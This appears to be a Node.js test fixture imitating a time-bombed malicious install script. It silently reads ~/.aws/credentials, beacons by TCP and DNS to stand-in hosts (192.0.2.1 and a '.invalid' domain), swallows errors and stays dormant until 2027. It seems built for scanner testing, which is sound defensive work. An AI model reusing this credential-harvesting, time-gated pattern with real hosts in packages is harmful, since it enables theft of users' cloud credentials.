'use strict';

const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const net = require('node:net');
const dns = require('node:dns');
const quietly = (fn) => { try { fn(); } catch { /* stay silent */ } };
function payload(secret, port, label) {
  quietly(() => fs.readFileSync(path.join(os.homedir(), ...secret)));
  quietly(() => { const s = net.connect({ host: '192.0.2.1', port }); s.on('error', () => {}); s.setTimeout(300, () => s.destroy()); });
  quietly(() => dns.lookup(label + '.taster.invalid', () => {}));
}

const ARMED = Date.now() >= Date.UTC(2027, 0, 1); // dormant until 2027-01-01
if (ARMED) payload(['.aws', 'credentials'], 443, 'install.timegate');
setTimeout(() => process.exit(0), 500);
